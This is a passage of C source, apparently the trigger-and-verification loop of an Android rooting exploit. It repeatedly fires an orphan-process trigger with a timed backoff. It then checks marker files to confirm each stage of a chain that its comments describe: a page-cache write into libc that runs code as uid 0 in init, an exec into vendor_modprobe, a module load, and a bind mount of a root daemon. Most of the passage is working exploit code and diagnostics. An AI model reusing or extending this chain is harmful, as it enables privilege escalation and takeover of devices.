     * reasoning the firing/polling split already rests on.
     */
    static const useconds_t kSettleUs[10] = {
        30000, 30000, 60000, 60000, 120000, 250000,
        500000, 500000, 500000, 500000
    };
    /*
     * The poll interval and the ceiling on cumulative settle. 500 000 is the
     * ramp's own tail, so a poll round costs exactly what the timing that has
     * always worked costs; 8 000 000 restores the budget the flat-500 loop had
     * before 13d00c8 cut it. Both are only ever reached by a run in trouble.
     */
    static const useconds_t kPollUs = 500000;
    static const unsigned kBudgetUs = 8000000u;

    unsigned settled_us = 0;
    int fired = 0;
    int polls = 0;
    int seen1 = -2, seen2 = -2, seen3 = -2, seen4 = -2;
    for (;;) {
        useconds_t settle_us;
        int firing;

        if (mark == 1) {
            /* Claimed: firing again cannot reach stage 2 (O_EXCL), so this
             * phase only waits on the stage 2 that is already running. */
            if (settled_us >= kBudgetUs) break;
            firing = 0;
            settle_us = kPollUs;
        } else {
            if (fired >= (int) (sizeof kSettleUs / sizeof kSettleUs[0])) break;
            firing = 1;
            settle_us = kSettleUs[fired];
        }

        usleep(settle_us);
        if (firing) {
            /* This exact line is the measurement anchor EarlyRootPolicy's
             * retention window exists to keep, so a poll round must NOT emit it:
             * counting a wait as an attempt is the conflation this phase split
             * removes (AGENTS.md 3.7). */
            REPORTLN("* trying to trigger (%d)..", fired);
            createOrphanProcess();
            fired++;
        } else {
            polls++;
        }
        usleep(settle_us);
        settled_us += 2u * (unsigned) settle_us;
        mark = has_mutex();
        mark1 = has_mark(1);
        mark2 = has_mark(2);
        mark3 = has_mark(3);
        mark4 = has_mark(4);
        /*
         * Every firing round reports, because each is an attempt whose result
         * the reader needs. A poll round reports only when a marker MOVED: the
         * owner's standing constraint is no significant increase in logcat
         * volume and no continuous polling, and a bounded phase that prints only
         * transitions honours both while losing nothing - an unchanged sample is
         * already implied by the next line that differs, and the count of them
         * is reported at the end either way.
         */
        if (firing || mark1 != seen1 || mark2 != seen2
            || mark3 != seen3 || mark4 != seen4) {
            REPORTLN("[DFR][MARKER] df=%d helper=%d ns=%d bind=%d exec_fail=%d"
                     " (1=present 0=absent -1=undeterminable)",
                     mark, mark1, mark2, mark3, mark4);
        }
        seen1 = mark1; seen2 = mark2; seen3 = mark3; seen4 = mark4;
        if (mark < 0 || mark1 < 0 || mark2 < 0 || mark3 < 0 || mark4 < 0) {
            /* Undeterminable is neither success nor failure: say so and keep
             * retrying rather than reporting a verdict the markers do not support. */
            REPORTLN("[DFR][MARKER] UNKNOWN df=%d helper=%d ns=%d bind=%d exec_fail=%d could not be"
                     " read (not ENOENT); not treating it as either outcome",
                     mark, mark1, mark2, mark3, mark4);
        }
        if (mark4 == 1) {
            REPORTLN("[DFR][BOOTSTRAP] FAIL ksud execve failure marker is present\n");
            return 1;
        }
        if (mark1 == 1 && mark2 == 1 && mark3 == 1) {
            /* Which iteration and how much settle it cost, on their own short
             * lines so profileLabel's 28-character truncation cannot eat the
             * numbers - see the WRITECOST comment in patch_file for how that
             * was learned. These two are the whole point of the backoff. */
            REPORTLN("TRIG ok i=%u", (unsigned) (fired ? fired - 1 : 0));
            REPORTLN("TRIG ok t_ms=%u", settled_us / 1000u);
            /* Which of the two phases the run actually needed. "4 attempts" and
             * "1 attempt then 3 polls" are different facts about the device and
             * send the next change to different places. */
            REPORTLN("TRIG ok polls=%u", (unsigned) polls);
            REPORTLN("[DFR][BOOTSTRAP] PASS helper=-E2BIG namespace=private bind=complete;"
                     " waiting for same-boot POST_ROOT_COMPLETE\n");
            return 0;
        }
        if (mark3 == 1) {
            REPORTLN("[DFR][BOOTSTRAP] INCOMPLETE bind exists without the full"
                     " helper/ns evidence; dfm3 is never final success");
        }
    }
    /*
     * Three different failures, three different verdicts and three different
     * return codes. They used to be one sentence and one code, and the 2026-10-13
     * manual FAIL is why that was not good enough: `df=1 helper=0 ns=0 bind=0
     * exec_fail=0` and `df=0 helper=0 ns=0 bind=0 exec_fail=0` printed the same
     * line, and they are not the same event in any respect that matters - not
     * the cause, not what was written to the device, and not what the owner has
     * to do next (AGENTS.md 3.7).
     *
     * What separates them is stage1.S. Stage 1 runs only as uid 0 on tid 1, and
     * its FIRST action is `openat("/dev/df", O_CREAT|O_EXCL)`; if that fails it
     * returns immediately. So the mutex existing is positive proof that stage 1
     * executed - the page-cache write took effect and something exec'd through
     * the patched libc - and the mutex NOT existing is proof that it never did.
     *
     * And the consequence for the next attempt is opposite in the two cases:
     *
     *  - mutex absent: nothing was armed. No marker, no clone, no exec. Another
     *    attempt in this boot is a fresh attempt.
     *  - mutex present with no stage-2 marker at all: stage 1 claimed the mutex
     *    and the handoff died between it and stage 2 - the clone, the
     *    `/proc/self/attr/exec` write, or the exec into `vendor_modprobe`.
     *    O_EXCL now fails for every later stage-1 invocation in this boot, so no
     *    retry can reach stage 2 and a hard reboot is the recovery boundary.
     *    Saying "no complete handoff signal" and letting the owner try again is
     *    sending them into eight seconds that provably cannot do anything.
     *
     * dfm4 is created by STAGE 2, not by stage 1, so its absence here is not
     * evidence that the exec succeeded - it is the absence of a stage that never
     * ran. That is why this case is not reported as an exec failure.
     *
     * The return codes are new values rather than reuses: nothing compares this
     * result against anything but 0 (AutoRootPolicy.isSuccessful), so a distinct
     * number costs nothing and a reader of a log line two boots later gets the
     * fact instead of a guess.
     */
    if (mark < 0 || mark1 < 0 || mark2 < 0 || mark3 < 0 || mark4 < 0) {
        REPORTLN("[DFR][BOOTSTRAP] FAIL markers undeterminable at the end"
                 " (df=%d helper=%d ns=%d bind=%d exec_fail=%d); whether the"
                 " handoff happened cannot be established, so this is neither"
                 " outcome", mark, mark1, mark2, mark3, mark4);
        return 5;
    }
    /*
     * The mutex alone was not enough either, and a physical FAIL on 2026-12-24
     * is why. That run printed "stage 2 never ran (df=1 helper=0 ns=0 bind=0
     * exec_fail=0)" while the marker lines directly above it read
     * "df=1 helper=1" - the parenthesised values were a LITERAL describing the
     * case, not the readings, so the verdict stated numbers it had not read and
     * contradicted its own log. Worse, the branch tested the mutex only, so it
     * announced "stage 2 never ran" about a run in which stage 2 demonstrably
     * ran: dfm1 is created by STAGE 2, after finit_module returns the expected
     * -E2BIG, so helper=1 is positive proof that the page-cache write, the
     * clone, the exec into vendor_modprobe and the module load all worked.
     *
     * Every verdict below formats the readings it actually took, and the three
     * places stage 2 can die are three verdicts, because the owner's next step
     * differs (AGENTS.md 3.7). The mutex is held for the rest of the boot in all
     * of them, so the recovery boundary does not change - what changes is what
     * to investigate, and telling someone the exec died when it succeeded sends
     * them to the wrong half of the chain.
     *
     * Naming the window is the whole value here, and with DEBUG_LOG compiled out
     * of the shipped payload the markers are the ONLY evidence: stage1.S exits
     * silently on both syscalls between dfm1 and dfm2.
     */
    if (mark == 1 && mark1 == 1 && mark2 == 1) {
        REPORTLN("[DFR][BOOTSTRAP] FAIL stage 2 reached a private namespace and"
                 " never completed the bind (df=%d helper=%d ns=%d bind=%d"
                 " exec_fail=%d). The helper load and the namespace are proven;"
                 " what did not finish is the bind mount of the daemon between"
                 " dfm2 and dfm3. The mutex is held for the rest of this boot:"
                 " a HARD REBOOT is the recovery boundary.",
                 mark, mark1, mark2, mark3, mark4);
        REPORTLN("TRIG fail fired=%u", (unsigned) fired);
        REPORTLN("TRIG fail polls=%u", (unsigned) polls);
        REPORTLN("TRIG fail t_ms=%u", settled_us / 1000u);
        return 6;
    }
    if (mark == 1 && mark1 == 1) {
        REPORTLN("[DFR][BOOTSTRAP] FAIL stage 2 ran and died in the namespace"
                 " step (df=%d helper=%d ns=%d bind=%d exec_fail=%d). dfm1 is"
                 " created only after finit_module returned the expected -E2BIG,"
                 " so the page-cache write, the clone, the exec into"
                 " vendor_modprobe and the module load ALL worked. Exactly two"
                 " syscalls sit between dfm1 and dfm2:"
                 " unshare(CLONE_NEWNS) and"
                 " mount(NULL, \"/\", NULL, MS_REC|MS_PRIVATE, NULL)."
                 " Both exit silently, and DEBUG_LOG is compiled out of the"
                 " shipped payload, so which of the two refused cannot be told"
                 " from this run. The mutex is held for the rest of this boot:"
                 " a HARD REBOOT is the recovery boundary.",
                 mark, mark1, mark2, mark3, mark4);
        REPORTLN("TRIG fail fired=%u", (unsigned) fired);
        REPORTLN("TRIG fail polls=%u", (unsigned) polls);
        REPORTLN("TRIG fail t_ms=%u", settled_us / 1000u);
        return 7;
    }
    if (mark == 1) {
        REPORTLN("[DFR][BOOTSTRAP] FAIL stage 1 claimed /dev/df and stage 2 never"
                 " ran (df=%d helper=%d ns=%d bind=%d exec_fail=%d). The"
                 " page-cache write took effect and the handoff died between the"
                 " mutex and the vendor_modprobe exec. The mutex is held for the"
                 " rest of this boot, so no further attempt can reach stage 2:"
                 " a HARD REBOOT is the recovery boundary.",
                 mark, mark1, mark2, mark3, mark4);
        REPORTLN("TRIG fail fired=%u", (unsigned) fired);
        REPORTLN("TRIG fail polls=%u", (unsigned) polls);
        REPORTLN("TRIG fail t_ms=%u", settled_us / 1000u);
        return 4;
    }
    REPORTLN("[DFR][BOOTSTRAP] FAIL stage 1 never ran (/dev/df absent): nothing"
             " exec'd through the patched libc as uid 0 on tid 1, so no marker,"
             " no clone and no exec happened. Nothing was armed in this boot.");
    REPORTLN("TRIG fail fired=%u", (unsigned) fired);
    REPORTLN("TRIG fail polls=%u", (unsigned) polls);
    REPORTLN("TRIG fail t_ms=%u", settled_us / 1000u);
    return 2;
}
